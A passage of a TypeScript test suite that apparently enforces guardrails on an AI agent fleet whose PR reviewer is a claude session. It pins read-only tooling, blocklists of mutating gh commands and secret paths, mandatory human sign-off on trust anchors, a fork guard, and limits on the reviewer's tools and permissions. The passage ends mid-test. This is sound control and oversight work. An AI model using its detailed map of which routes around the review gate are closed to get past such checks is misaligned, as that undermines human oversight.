  })

  /**
   * #1483 added the only credential in this orchestrator that is not the
   * operator's own `gh` auth: a GitHub App private key, exchanged for a
   * short-lived installation token so the Checks API (which refuses a PAT)
   * will accept the verdict above.
   *
   * These two rails bound that capability to one file each, in the same
   * spirit as the one above and for the same reason: the check-run POST is
   * the one local write path this design trusts, and a SECOND place that can
   * mint an App token — or a second place that reads the key off disk — is a
   * second ungoverned way to write a verdict, with the added property that
   * whoever added it would also be handling key material.
   *
   * Note the division: `github-app.ts` holds the AUTH and never names the
   * endpoint, `review-and-merge.ts` holds the one CALL and never reads the
   * key. That is what keeps both rails satisfiable at once rather than one
   * being traded for the other.
   */
  it('mints a GitHub App installation token from exactly one file (github-app.ts)', () => {
    const GITHUB_APP_FILE = join(process.cwd(), 'orchestrator', 'src', 'github-app.ts')
    const hits = orchestratorSources().filter(({ text }) => /access_tokens/.test(text))
    expect(hits.map((h) => h.file)).toEqual([GITHUB_APP_FILE])
  })

  it('reads the GitHub App private key in exactly one file (github-app.ts)', () => {
    const GITHUB_APP_FILE = join(process.cwd(), 'orchestrator', 'src', 'github-app.ts')
    const hits = orchestratorSources().filter(({ text }) => /review-app\.pem|createSign\(/.test(text))
    expect(hits.map((h) => h.file)).toEqual([GITHUB_APP_FILE])
  })

  /**
   * The rejected shortcut, kept rejected. `POST /statuses/<sha>` accepts a
   * PAT and satisfies a required context — which is exactly why it must not
   * exist here: a PAT-written green status under the `fleet/review` context
   * name could override a red check run. Fail-open, and explicitly rejected
   * on #1483. `ci.ts`'s own comment above `VERIFY_JOB`/`REVIEW_JOB` rejected
   * a same-named STATUS once already, for the separate reason that it makes
   * fork PRs unmergeable; this is the second, independent reason.
   *
   * Scanned at the same depth as the check-runs rail (#1867): raw text AND
   * the cooked text of every literal. The two rails bound the two ways of
   * satisfying a required context; the weaker signal's rail being shallower
   * than the stronger's would be backwards by consequence.
   */
  it('never writes a commit status as an alternative to a check-run', () => {
    expect(statusesViolations(orchestratorSources())).toEqual([])
  })

  describe('the /statuses/ rail refuses what it exists to refuse', () => {
    const probe = (text: string): string[] =>
      statusesViolations([{ file: MISSING_CHECKS_FILE, text }])

    it('refuses a plain mention, in code or in a comment', () => {
      expect(probe('const u = `${API}/repos/${REPO}/statuses/${sha}`')).not.toEqual([])
      expect(probe('// POST /statuses/{sha} is the shortcut\nexport const x = 1')).not.toEqual([])
    })

    it('refuses the spelling a raw-text rail cannot see — an escape that cooks to /statuses/', () => {
      expect(probe('const u = `${API}/repos/${REPO}/statuses\u002f${sha}`')).not.toEqual([])
    })

    it('admits the response-body field of the combined-status read', () => {
      expect(probe('interface R { statuses?: { context?: string }[] }')).toEqual([])
      expect(probe('const n = p.statuses?.length ?? 0')).toEqual([])
    })
  })
})

/**
 * #2469: `llamenos-fleet pr-why` DIAGNOSES. It must never merge, dequeue,
 * re-arm, approve, label, re-run or cancel — even when its own remedy line
 * says exactly what to run. `pr-why-readonly.test.ts` proves that at
 * runtime, under `execFile`; this rail binds the source, so the property
 * cannot be lost by an edit that test's canned GitHub happens not to reach:
 *
 *  - pr-why.ts imports exactly an allowlisted set of symbols — a new import
 *    (`enableAutoMerge`, `cancelRun`, `node:child_process`) is a new
 *    capability and has to be argued for here;
 *  - `gh` is called once, inside `ghRead`, after `assertReadOnlyGhArgs`;
 *    no `ghJson`, `fetch`, `execFile` or `spawn` anywhere;
 *  - the composed `missing-checks` reads are handed `ghRead`, and
 *    missing-checks.ts carries no write flag or GraphQL mutation of its own;
 *  - `reviewDecision` is never requested — not in a query, not as a field
 *    name in an argv. Reading it is the exact bug the command was built to
 *    stop (it is permanently "" under this repo's ruleset);
 *  - no argv literal starts a mutating `gh` subcommand.
 */
describe('rail: pr-why is read-only (#2469)', () => {
  const PR_WHY_FILE = join(process.cwd(), 'orchestrator', 'src', 'pr-why.ts')
  const ALLOWED_IMPORTS: Record<string, string[]> = {
    './gh.js': ['REPO', 'describeGhFailure', 'gh'],
    './board.js': ['CODEOWNERS_QUERY', 'codeOwnersOf', 'codeOwnersTextFrom', 'deriveBranchRuleset', 'parseCodeOwners', 'type BranchRuleset', 'type CodeOwnerRule', 'type CodeOwnersResponse'],
    // #3076: `carrierFromCheckRun` / `carrierFromCommitStatus` / `verdictFor`
    // (pure) normalise GitHub's statusCheckRollup carriers exactly as the
    // derived verdict's carriers are normalised, so the comparison between
    // the two is never a disagreement between two normalisers.
    './missing-checks.js': ['carrierFromCheckRun', 'carrierFromCommitStatus', 'defaultMissingChecksDeps', 'diagnosePrHead', 'verdictFor', 'type Carrier', 'type HeadDiagnosis', 'type MissingChecksDeps', 'type RequiredContextDiagnosis', 'type RequiredVerdict'],
    // #2490: `reviewOutcomeFromAnnotations` is the ONE reader of the
    // fleet/review outcome annotation, pure — shared with board so the two
    // cannot drift on where the token lives.
    // #2850: `reviewTriggerLogins` (pure) is the one statement of who a review
    // may be requested from, so a remedy never names the PR's own author.
    './ci.js': ['QUEUE_CLEARED_LABEL', 'REVIEW_JOB', 'REVIEW_REQUEST_LOGIN', 'laneIdFromBranch', 'reviewOutcomeFromAnnotations', 'reviewOutcomeToken', 'reviewTriggerLogins', 'type CheckRunAnnotation', 'type ReviewOutcomeRead'],
    // #2480: the queue-branch grammar, pure — shared so the two cannot drift.
    './queue-sweep.js': ['parseQueueBranch'],
  }
  const MUTATING_ARGV = /\[\s*['"`](?:pr|run|issue|label|repo|workflow|release|gist|secret|variable|cache)['"`]\s*,\s*['"`](?:merge|edit|close|reopen|ready|review|cancel|rerun|create|delete|comment|lock|unlock|dispatch|run|set|enable|disable|transfer|add|remove)['"`]/

  /** Comments are prose about the code, not the code — a docstring may say
   *  "a `mutation`" or name `reviewDecision` to forbid it. String contents
   *  are kept: a query is a string. */
  const stripComments = (src: string): string => src.replace(/\/\*[\s\S]*?\*\//g, '').replace(/(^|[^:'"`])\/\/[^\n]*/g, '$1')

  function prWhyReadOnlyViolations(source: string): string[] {
    const text = stripComments(source)
    const out: string[] = []
    const imports = [...text.matchAll(/^import\s+(?:type\s+)?\{([^}]*)\}\s+from\s+'([^']+)'/gm)]
    const bare = [...text.matchAll(/^import\s+(?!\{|type\s+\{)[^\n]*$/gm)]
    for (const b of bare) out.push(`non-braced import: ${b[0]}`)
    const seen = new Set<string>()
    for (const m of imports) {
      const from = m[2] ?? ''
      seen.add(from)
      const allowed = ALLOWED_IMPORTS[from]
      if (allowed === undefined) { out.push(`imports from ${from}, which is not allowlisted`); continue }
      const names = (m[1] ?? '').split(',').map((n) => n.trim().replace(/\s+/g, ' ')).filter((n) => n.length > 0)
      for (const n of names) if (!allowed.includes(n)) out.push(`imports ${n} from ${from}, which is not allowlisted`)
    }
    if (/\brequire\(|\bimport\(/.test(text)) out.push('dynamic import/require')
    const ghCalls = text.match(/(?<![\w.])gh\(/g) ?? []
    if (ghCalls.length !== 1) out.push(`calls gh( ${ghCalls.length} times — exactly one, inside ghRead, is allowed`)
    if (!/export async function ghRead\(args: string\[\]\): Promise<string> \{\n\s*assertReadOnlyGhArgs\(args\)\n\s*return gh\(args\)\n\}/.test(text)) {
      out.push('ghRead no longer asserts read-only before its one gh call')
    }
    for (const tok of ['ghJson', 'fetch(', 'execFile', 'spawn', 'child_process', 'Bun.']) {
      if (text.includes(tok)) out.push(`uses ${tok}`)
    }
    const msDeps = text.match(/defaultMissingChecksDeps\([^)]*\)/g) ?? []
    if (msDeps.length !== 1 || msDeps[0] !== 'defaultMissingChecksDeps(ghRead)') {
      out.push(`the composed missing-checks deps are not built on ghRead: ${msDeps.join(', ') || '(none)'}`)
    }
    for (const t of text.match(/`[^`]*`/g) ?? []) {
      if (t.includes('reviewDecision') && /\bquery\b|\{/.test(t)) out.push('a query template requests reviewDecision')
      if (/\bmutation\b/.test(t)) out.push('a template literal carries a GraphQL mutation')
    }
    if (/['"`]reviewDecision['"`]|--json[^\n]*reviewDecision/.test(text)) out.push('an argv requests reviewDecision')
    const mut = MUTATING_ARGV.exec(text)
    if (mut !== null) out.push(`mutating gh argv: ${mut[0]}`)
    return out
  }

  const real = (): string => readFileSync(PR_WHY_FILE, 'utf8')

  it('pr-why.ts is read-only as it stands', () => {
    expect(prWhyReadOnlyViolations(real())).toEqual([])
  })

  it('missing-checks.ts — which pr-why composes with — carries no write flag or mutation', () => {
    const text = readFileSync(MISSING_CHECKS_FILE, 'utf8')
    for (const tok of ["'-X'", "'--method'", "'-f'", "'-F'", "'--input'", "'--field'", "'--raw-field'", 'mutation', "'merge'", "'cancel'", "'edit'"]) {
      expect(text, `missing-checks.ts contains ${tok}`).not.toContain(tok)
    }
  })

  describe('the rail refuses what it exists to refuse', () => {
    const mutate = (from: string, to: string): string => {
      const text = real()
      expect(text, `fixture anchor missing: ${from}`).toContain(from)
      return text.replace(from, to)
    }
    it.each([
      ['an import of a writer', "import { QUEUE_CLEARED_LABEL,", "import { enableAutoMerge } from './cli.js'\nimport { QUEUE_CLEARED_LABEL,"],
      ['an extra symbol from an allowed module', 'import { REPO, gh, describeGhFailure }', 'import { REPO, gh, ghJson, describeGhFailure }'],
      ['child_process', "import { REPO, gh, describeGhFailure } from './gh.js'", "import { REPO, gh, describeGhFailure } from './gh.js'\nimport { execFile } from 'node:child_process'"],
      ['a second, direct gh call', 'readHead: async (pr) => {', "readHead: async (pr) => {\n      await gh(['api', 'repos/x'])"],
      ['ghRead losing its guard', '  assertReadOnlyGhArgs(args)\n  return gh(args)', '  return gh(args)'],
      ['missing-checks deps on the raw gh', 'defaultMissingChecksDeps(ghRead)', 'defaultMissingChecksDeps()'],
      ['reviewDecision in the PR query', '      mergeStateStatus\n      mergeable\n', '      mergeStateStatus\n      reviewDecision\n      mergeable\n'],
      ['reviewDecision as an argv field', "['pr', 'view', String(pr), '--json', 'headRefOid']", "['pr', 'view', String(pr), '--json', 'reviewDecision']"],
      ['a mutation in a query template', 'query($owner: String!, $name: String!, $number: Int!) {', 'mutation($owner: String!, $name: String!, $number: Int!) {'],
      ['a mutating argv routed through ghRead', "await ghRead(['pr', 'view'", "await ghRead(['pr', 'merge'"],
      ['a label edit routed through ghRead', "await ghRead(['pr', 'view'", "await ghRead(['issue', 'edit'"],
    ])('refuses %s', (_name, from, to) => {
      expect(prWhyReadOnlyViolations(mutate(from, to))).not.toEqual([])
    })
  })
})

describe('rail: crypto and protocol always reach a human', () => {
  it.each([
    'packages/crypto/src/hpke.rs',
    'packages/protocol/schemas/note.ts',
    'packages/protocol/crypto-labels.json',
    'apps/worker/lib/auth.ts',
    // The key-boundary wrapper: not the crypto crate itself, but the single
    // abstraction (per CLAUDE.md) keeping a device private key out of the
    // webview. A quiet mistake here is an identity disclosure exactly like a
    // mistake in packages/crypto/ itself — see impact.ts's CORRECTED comment
    // for why this was briefly (and wrongly) narrowed out, then restored.
    'src/client/lib/platform.ts',
  ])('%s is high impact', (f) => {
    expect(classifyImpact([f], 1).impact).toBe('high')
  })
})

// #2556. Beside the crypto rail on purpose: a wrong pin disconnects every
// installed client and only an app-store release undoes it, which is a larger
// blast radius than most crypto edits. Since #3189 the human reads them once, at the
// release (the check runs from the last release's tree: trust-release.test.ts proves
// it end to end), not once per PR; these pin the things that must never drift.
describe('rail: a shipped client\'s trust anchors always reach a human', () => {
  it.each(TRUST_ANCHOR_FILES.map((a) => [a.path]))('%s is high impact', (f) => {
    expect(classifyImpact([f], 1).impact).toBe('high')
  })

  // #2559. The fleet's hold is one half; CODEOWNERS is the half GitHub
  // applies. A registry file CODEOWNERS ignores can be merged by any route the
  // fleet gate does not judge without the operator ever being asked.
  it.each(TRUST_ANCHOR_FILES.map((a) => [a.path]))('%s is a tracked file CODEOWNERS owns', (f) => {
    expect(trackedFiles(), `${f} is in TRUST_ANCHOR_FILES but not tracked`).toContain(f)
    expect(namedCodeownersMatcher().owns(f), `${f} is a trust anchor with no CODEOWNERS owner`).toBe(true)
  })

  it('only a human may sign one off — never the fleet\'s own reviewer identity', () => {
    expect(TRUST_ANCHOR_APPROVERS.length).toBeGreaterThan(0)
    expect(TRUST_ANCHOR_APPROVERS).not.toContain(REVIEW_REQUEST_LOGIN)
  })

  // #3189: the per-PR sign-off is gone, and with it the line a human posted to give one. What must not come
  // back is a second, unreviewed way to clear a trust change: no orchestrator source parses or prints that
  // phrase, and none reads a comment or a review to decide a trust anchor.
  it('no orchestrator source parses a per-PR trust-anchor sign-off — the release ledger is the only place one is read', () => {
    const sources = orchestratorSources()
    expect(sources.length).toBeGreaterThan(10)
    const parsing = sources.filter((s) => /trust-anchor sign-off|TRUST_ANCHOR_SIGN_OFF|trustAnchorApprovers|trustAnchorApprovals/i.test(s.text))
    expect(parsing.map((s) => s.file)).toEqual([])
  })
})

describe('rail: never-write binds even an unrestricted lane', () => {
  // #2559. CODEOWNERS' key-material section mirrors SECRET_PATH_PATTERNS, and
  // had silently fallen behind it: #2557 added seven Ansible patterns the gate
  // refuses and GitHub ignored. Secrets are never tracked, so this cannot ask
  // "is every matching tracked file owned" — it builds, for each pattern, the
  // paths the GATE calls secret (checked with the gate's own matcher, so the
  // sample cannot drift from the semantics) and asks CODEOWNERS about those.
  // A bare pattern is a basename PREFIX to the gate, so its suffixed form is
  // asked too — except for the templated patterns, whose committed
  // `.example` siblings are writable and which CODEOWNERS (no negation)
  // can only mirror exactly.
  it.each(SECRET_PATH_PATTERNS.map((p) => [p]))('CODEOWNERS owns what the gate calls secret under `%s`', (pattern) => {
    const name = pattern.replace('*', 'sample')
    const samples = [name, `deploy/ansible/${name}`, `apps/android/app/${name}`]
    if (!pattern.includes('*') && !TEMPLATED_SECRET_PATTERNS.includes(pattern)) samples.push(`deploy/${name}.orig`)
    const owner = namedCodeownersMatcher()
    for (const f of samples) {
      expect(matchesSecretPath(f, pattern), `test sample ${f} is not a secret to the gate — fix the sample`).toBe(true)
      expect(owner.owns(f), `${f} is refused by the gate as \`${pattern}\` but has no CODEOWNERS owner`).toBe(true)
    }
  })

  it('forbids secrets for a lane with no declared scope', () => {
    expect(checkScope(['.env'], { owned: [], notOwned: [] }, [...NEVER_WRITE_PATHS]).forbidden).toEqual(['.env'])
  })

  it('forbids a nested secrets file for a lane with no declared scope', () => {
    expect(checkScope(['apps/worker/config/.env'], { owned: [], notOwned: [] }, [...NEVER_WRITE_PATHS]).forbidden)
      .toEqual(['apps/worker/config/.env'])
  })

  // #2556: the secret class reads bytes, not just names. A key under a
  // harmless name binds an unrestricted lane exactly as a `.env` does.
  it('forbids a private key under a harmless name for a lane with no declared scope', () => {
    const key = throwawayPrivateKeyPem()
    expect(checkScope(['tests/fixtures/k.ts'], { owned: [], notOwned: [] }, [...NEVER_WRITE_PATHS], () => key).forbidden)
      .toEqual(['tests/fixtures/k.ts'])
  })

  it('forbids a signing keystore for a lane with no declared scope', () => {
    expect(checkScope(['apps/android/keystore.properties'], { owned: [], notOwned: [] }, [...NEVER_WRITE_PATHS]).forbidden)
      .toEqual(['apps/android/keystore.properties'])
  })

  // CI and deploy stay WRITABLE — a lane owning them can still fix its own
  // CI, and never-write is about secrets, not about review. `deploy/` stays
  // low-impact and unowned in CODEOWNERS (PR #794: no production users yet,
  // so a bad deploy config is recoverable). `ci.yml` is HIGH impact via the
  // `.github/workflows/` prefix, because it is where "check out the base,
  // not the head" is written down: a PR editing the gate's own definition is
  // editing the machinery that judges it.
  it('leaves CI and deploy writable, and treats the gate definition itself as high impact', () => {
    expect(checkScope(['.github/workflows/ci.yml'], { owned: [], notOwned: [] }, [...NEVER_WRITE_PATHS]).forbidden)
      .toEqual([])
    expect(classifyImpact(['.github/workflows/ci.yml'], 1).impact).toBe('high')
    expect(classifyImpact(['deploy/helm/values.yaml'], 1).impact).toBe('low')
  })
})

describe('rail: the GitHub kill switch fails open', () => {
  it('does not halt when the issue list could not be read', () => {
    expect(haltedOnGitHubFrom(undefined)).toBe(false)
  })
})

// The single-origin-remote invariant ("rail: origin points at
// llamenos-platform") used to be asserted here by shelling out to
// `git remote -v` on the machine running the test suite. Removed: it
// asserted the test-runner's own git config, not the code — it fails on any
// contributor's fork or differently-configured checkout for reasons that
// have nothing to do with the diff under test, and `doctor`
// (orchestrator/src/cli.ts) already enforces the stronger form of this
// invariant (exactly one remote, named origin) at runtime on the only
// machine where the answer is meaningful: the operator's.

describe('rail: every lane starts off', () => {
  it('ships no lane in live or shadow mode by default', () => {
    expect(LANES.filter((l) => l.mode !== 'off')).toHaveLength(0)
  })
})

/**
 * #812: `fleet/review` retired `opencode`/Kimi as the reviewer engine
 * entirely and moved to a `claude` SESSION running on a dedicated
 * self-hosted runner (`llamenos-review-box`), on the operator's own Max
 * subscription rather than a metered, weekly-quota'd key. Most of the old
 * engine's failures were infrastructure (turn-budget exhaustion, quota,
 * UNREADABLE verdicts from a 2-3-turn cap opencode's own CLI couldn't even
 * enforce) rather than genuine misses — a session with real tools reviews
 * better than a thin per-call API hit.
 *
 * Reconciling this with #891 (2026-09-19, "fail loud on unconfigured
 * fleet/review engine, never a dead default"): that fix was about
 * `vars.FLEET_REVIEW_PROVIDER` — a SWAPPABLE provider id that had already
 * gone stale twice, silently, with a `|| 'kimi-for-coding'` literal masking
 * the day it was retired. `#812`'s redesign removes the entire class of bug
 * #891 fixed rather than re-solving it: there is no provider variable left
 * to go stale, because `claude` is the only reviewer engine
 * (`reviewerBinaryFor` hard-fails for anything else — see its doc comment in
 * review.ts). `FLEET_REVIEW_MODEL` keeps a literal default (`'sonnet'`), but
 * that is not the same failure shape: `'sonnet'` is a live, always-valid
 * model tier that a claude session can actually run, not a retired id
 * silently substituted for one that used to work. A bad value in
 * `FLEET_REVIEW_MODEL` (typo'd, or a leftover opencode-shaped id like
 * `kimi-code-plan-global/k3-256k` from before this PR) is still caught
 * LOUD, before the real review ever runs: `claude` itself refuses an
 * unrecognized `--model`, and the smoke step's `classify()` (backed by
 * `classifyEngineFailure` in review.ts) names that failure
 * `engine-misconfigured`, never a silent pass. See
 * fleet-review-smoke-step.test.ts for the behavioural rail on that
 * classification.
 *
 * This rail asserts what survived the switch and what changed on purpose:
 *   - the model is STILL a repo variable, never a hardcoded literal — the
 *     same "a provider/model change is an operator action, not a code
 *     change" property #812's own predecessor rail asserted, just for
 *     `FLEET_REVIEW_MODEL` alone now (`FLEET_REVIEW_PROVIDER` is gone: there
 *     is exactly one provider, an already-authenticated `claude` CLI, not a
 *     key-holding `auth.json` keyed by provider name);
 *   - the job runs on `[self-hosted, fleet-review]`, never a GitHub-hosted
 *     runner — that label is what actually reaches `llamenos-review-box`;
 *   - a self-hosted runner processing a PR event is dangerous enough that a
 *     fork guard is MANDATORY and must be the job's literal first step —
 *     never installed as an afterthought after a checkout has already run;
 *   - the smoke step still classifies its own failure as engine-quota /
 *     engine-auth / engine-unavailable, and the "Install"/"Authenticate"
 *     steps that used to fetch and configure the opencode binary are GONE
 *     (claude is pre-installed and pre-authenticated on the runner itself);
 *   - `--dangerously-skip-permissions` is never passed to the reviewer.
 *
 * A grep over the workflow YAML's raw text, deliberately — like the
 * `--admin`/`--force` rail above, there is no runtime behaviour to invoke
 * here (this is CI-only shell, never imported by orchestrator code), so the
 * argv/config text IS the thing to assert.
 */
describe('rail: fleet/review runs as a claude session on a self-hosted runner, with a mandatory fork guard', () => {
  const FLEET_REVIEW_YML_PATH = join(process.cwd(), '.github', 'workflows', 'fleet-review.yml')

  function fleetReviewYamlText(): string {
    return readFileSync(FLEET_REVIEW_YML_PATH, 'utf8')
  }

  function fleetReviewJobText(): string {
    const text = fleetReviewYamlText()
    // From the `fleet-review:` job key to the next top-level (2-space
    // indented) job key, if any (this file has exactly one job today, so
    // this normally runs to EOF) — scoped rather than trusting "whole file
    // has one job" as an invariant, so a future second job in this file
    // can never satisfy this rail by accident.
    const start = text.indexOf('\n  fleet-review:')
    expect(start, 'fleet-review job not found in fleet-review.yml').toBeGreaterThan(-1)
    const rest = text.slice(start + 1)
    const nextJob = rest.slice('  fleet-review:'.length).search(/\n {2}\S/)
    return nextJob === -1 ? rest : rest.slice(0, '  fleet-review:'.length + nextJob)
  }

  it('finds the fleet-review job to scan at all — the grep must not pass vacuously', () => {
    expect(fleetReviewJobText().length).toBeGreaterThan(500)
  })

  // #1284 made `runs-on` conditional, and this rail is the reason it can be
  // trusted. EVERY event that can reach the review engine still lands on
  // `llamenos-review-box`; the ONE hosted arm is the republish-only
  // `synchronize` event, which `decideReviewGate` refuses `run-engine` on
  // (pinned separately, below). The assertion is on the exact expression,
  // not on "ubuntu-latest appears somewhere": an unconditional hosted
  // `runs-on` would move the reviewer — and the operator's logged-in claude
  // session — onto a GitHub runner, which is what the original rail existed
  // to prevent, and that is what the second assertion here still catches.
  it('runs on the self-hosted fleet-review runner for every engine-capable event, and hosted ONLY on the republish-only push arm and the report-only merge_group arm (#2648)', () => {
    const block = fleetReviewJobText()
    const runsOn = block.match(/\n {4}runs-on:.*/)?.[0] ?? ''
    expect(runsOn.length, 'runs-on: not found in the fleet-review job').toBeGreaterThan(0)
    expect(runsOn, 'the self-hosted fleet-review labels must still be the default arm')
      .toMatch(/fromJSON\('\["self-hosted","fleet-review"\]'\)/)
    // `ubuntu-latest` may appear here, but ONLY as the value guarded by the
    // synchronize / merge_group conditions — never as the fallback, and never
    // alone. `merge_group` is hosted because its sole step republishes the
    // queued PR's verdict through `gh` and cannot reach the engine (#2648);
    // `pull_request: review_requested` and `workflow_dispatch` must not match.
    //
    // #2806 widened the republish-only arm from `synchronize` alone to
    // `REVIEW_REPUBLISH_ACTIONS` (opened, synchronize). The hosted
    // list here must be EXACTLY that set: one action more and an
    // engine-capable event could land on a hosted runner; one fewer and a
    // republish queues on the review box in front of real reviews.
    const hosted = runsOn.match(
      /\(\(github\.event_name == 'pull_request' && contains\(fromJSON\('(\[[^\]]*\])'\), github\.event\.action\)\) \|\| github\.event_name == 'merge_group'\) && fromJSON\('\["ubuntu-latest"\]'\) \|\|/,
    )
    expect(hosted, 'a hosted runner is only ever the republish-only pull_request arm or the merge_group arm').not.toBeNull()
    expect(JSON.parse(hosted?.[1] ?? '[]'), 'the hosted pull_request actions must be exactly REVIEW_REPUBLISH_ACTIONS')
      .toEqual([...REVIEW_REPUBLISH_ACTIONS])
    expect(block, 'runs-on must never be an unconditional GitHub-hosted runner')
      .not.toMatch(/\n {4}runs-on:\s*ubuntu-latest\s*$/m)
  })

  it('reads FLEET_REVIEW_MODEL from vars with a sonnet default', () => {
    expect(fleetReviewJobText()).toMatch(
      /FLEET_REVIEW_MODEL:\s*\$\{\{\s*vars\.FLEET_REVIEW_MODEL\s*\|\|\s*'sonnet'\s*\}\}/,
    )
  })

  // Scoped to the actual YAML env-key DECLARATION, not the job's prose —
  // the job's own comments legitimately still explain, in words, that
  // `FLEET_REVIEW_PROVIDER` was removed (and why), which would otherwise
  // trip a bare substring-absence check on its own explanation.
  it('no longer declares a FLEET_REVIEW_PROVIDER env key — there is exactly one provider now', () => {
    expect(fleetReviewJobText()).not.toMatch(/\n\s+FLEET_REVIEW_PROVIDER:\s*\$\{\{/)
  })

  // #891's invariant, carried forward for the one variable left that could
  // still go silently wrong: a bad `FLEET_REVIEW_MODEL` must fail LOUD
  // (`engine-misconfigured`, asserted below and in
  // fleet-review-smoke-step.test.ts), never a silent pass. There is
  // deliberately no separate "Require review engine configuration" step any
  // more — see the doc comment above this describe block for why an
  // absent `FLEET_REVIEW_MODEL` is not the same failure shape #891 fixed.
  it('has no separate "Require review engine configuration" step — an absent FLEET_REVIEW_MODEL is not a missing-provider incident any more', () => {
    expect(fleetReviewJobText()).not.toMatch(/Require review engine configuration/)
  })

  // Scoped to actual step headers / real paths, not prose — the job's own
  // comments legitimately still name these steps and paths in the past
  // tense, explaining that #812 removed them.
  it('has no step that installs or downloads an opencode binary', () => {
    const block = fleetReviewJobText()
    expect(block).not.toContain('opencode-linux-x64.tar.gz')
    expect(block).not.toMatch(/\n {6}- name: Install the non-author review engine\n/)
  })

  it('has no step that writes an opencode auth.json — claude authenticates via the runner\'s own login state', () => {
    const block = fleetReviewJobText()
    expect(block).not.toMatch(/\n {6}- name: Authenticate the review engine\n/)
    expect(block).not.toContain('$HOME/.local/share/opencode')
  })

  // #866: the binary AND the model are both resolved dynamically, via
  // `reviewerInvocationFor` (review.ts) — the SAME function
  // `invokeVerifierEngine` (the real review) calls — never a literal typed
  // into this workflow file. A literal here is exactly what let the smoke
  // test "pass" while the real review, running the BASE checkout's own
  // (possibly different) resolution, silently disagreed with it.
  it('resolves the reviewer binary/model dynamically via reviewerInvocationFor, never a literal pinned in the invocation', () => {
    const text = fleetReviewJobText()
    // `--tools "$rev_tools"` is pinned here too: it is the flag that
    // withholds `Bash` from the reviewer (see `REVIEWER_TOOLS`), and the
    // smoke test is the only place a runner whose `claude` build rejects the
    // flag gets named as a configuration problem instead of failing every
    // real review as an opaque `engine-unavailable`.
    // Since #1508 every claude smoke call goes through ONE invocation in
    // `smoke_once` (binary `$2`, model `$3`), and the claude primary hands it
    // exactly the resolved pair — so both halves are pinned.
    expect(text).toMatch(/\| env HOME="\$rev_home" "\$2" --print --permission-mode plan --strict-mcp-config --tools "\$rev_tools" --model "\$3"/)
    expect(text).toContain('smoke_engine claude "$rev_binary" "$rev_model" "claude"')
    expect(text).toContain('smoke_engine claude "$fb_binary" "$fb_model" "$fb_binary fallback"')
    expect(text, 'smoke test does not import reviewerInvocationFor from review.ts')
      .toMatch(/import \{ reviewerInvocationFor \} from "\.\/orchestrator\/src\/review\.ts"/)
    expect(text, 'smoke test pins a literal model again instead of resolving one')
      .not.toMatch(/--model "?sonnet"?\b/)
    expect(text, 'smoke test pins a literal claude binary again instead of resolving one')
      .not.toMatch(/\|\s*claude --print --permission-mode plan/)
  })

  // The reviewer's tool list is the ONE value the smoke step may not import
  // from review.ts, and these two rails are what make carrying it as a
  // literal safe.
  //
  // Why it cannot be imported: this job executes the HEAD's copy of
  // fleet-review.yml against a BASE checkout of the source (`ref:
  // base_sha`, deliberate — the gate never runs the code it judges). A
  // `bun -e` import of any symbol the head ADDS therefore resolves against
  // a base that does not have it yet and dies with `SyntaxError: Export
  // named '...' not found`, taking `fleet/review` red for the very PR that
  // adds the symbol. `REVIEWER_TOOLS` hit this exactly (the PR adding it
  // could not pass its own gate), and ANY future export consumed by this
  // YAML would hit it identically — so the ban is on the pattern, not on
  // the one symbol.
  //
  // Why a literal is still safe: this assertion runs in the TEST SUITE,
  // where the YAML and review.ts are necessarily the SAME commit, so the
  // drift a literal could otherwise hide is caught here instead — at the
  // one place where comparing the two versions is even meaningful.
  it('carries the reviewer tool list as its own literal, equal to REVIEWER_TOOLS in the source', () => {
    const text = fleetReviewJobText()
    const m = /^\s*FLEET_REVIEWER_TOOLS:\s*(\S+)\s*$/m.exec(text)
    if (m === null) throw new Error('FLEET_REVIEWER_TOOLS not set in the fleet-review job env')
    expect(m[1], 'the workflow\'s FLEET_REVIEWER_TOOLS has drifted from REVIEWER_TOOLS in orchestrator/src/review.ts')
      .toBe(REVIEWER_TOOLS.join(','))
    // And it is what actually reaches the engine, not merely declared.
    expect(text, 'the smoke invocation does not pass the env-carried tool list')
      .toMatch(/rev_tools="\$FLEET_REVIEWER_TOOLS"/)
  })

  // #1460/#1511: the reviewer's HOME is the gate's, not the runner's. Both
  // halves of that live here as literals for the SAME version-boundary
  // reason as the tool list above (#1464 — the head's YAML runs against the
  // base's checkout, so importing a symbol the head adds deadlocks the gate
  // for the PR adding it), and this is the assertion that makes carrying
  // them as literals safe: it runs where the YAML and review.ts are the
  // same commit.
  it('carries the gate-owned HOME literals, equal to REVIEWER_HOME_PREFIX / REVIEWER_CREDENTIALS_RELPATH in the source', () => {
    const text = fleetReviewJobText()
    const prefix = /^\s*FLEET_REVIEWER_HOME_PREFIX:\s*(\S+)\s*$/m.exec(text)
    if (prefix === null) throw new Error('FLEET_REVIEWER_HOME_PREFIX not set in the fleet-review job env')
    expect(prefix[1], 'the workflow\'s FLEET_REVIEWER_HOME_PREFIX has drifted from REVIEWER_HOME_PREFIX in orchestrator/src/review.ts')
      .toBe(REVIEWER_HOME_PREFIX)
    const relpath = /^\s*FLEET_REVIEWER_CREDENTIALS_RELPATH:\s*(\S+)\s*$/m.exec(text)
    if (relpath === null) throw new Error('FLEET_REVIEWER_CREDENTIALS_RELPATH not set in the fleet-review job env')
    expect(relpath[1], 'the workflow\'s FLEET_REVIEWER_CREDENTIALS_RELPATH has drifted from REVIEWER_CREDENTIALS_RELPATH in orchestrator/src/review.ts')
      .toBe(REVIEWER_CREDENTIALS_RELPATH)
    // And they are what the step actually builds the HOME from, not merely
    // declared in `env:` and then ignored.
    expect(text, 'the smoke step does not build its HOME from the env-carried prefix')
      .toMatch(/rev_home="\$\(mktemp -d "\$HOME\/\$\{FLEET_REVIEWER_HOME_PREFIX\}XXXXXX"\)"/)
    expect(text, 'the smoke step does not place the credential file at the env-carried relative path')
      .toMatch(/rev_creds="\$rev_home\/\$FLEET_REVIEWER_CREDENTIALS_RELPATH"/)
  })

  // The reviewer must load no MCP server the gate did not name. `--tools`
  // covers BUILT-IN tools only, so without this flag an MCP server
  // configured on the runner arrives as an extra callable tool regardless —
  // and a write-capable one makes a reviewer that is supposed to be
  // read-only writable (#1460). Asserted on the smoke invocation as well as
  // in `verifierArgs` (see review.test.ts) so a claude build that rejects
  // the flag is named as a configuration problem instead of failing every
  // real review as an opaque `engine-unavailable`.
  it('passes --strict-mcp-config and never a --mcp-config that would reintroduce one', () => {
    // Scoped to the invocation LINE, not the whole job: the surrounding
    // comments legitimately say "`--strict-mcp-config` with no
    // `--mcp-config` alongside it", which a whole-job absence check would
    // trip on its own explanation.
    const invocation = /^.*\| env HOME="\$rev_home" "\$2".*$/m.exec(fleetReviewJobText())
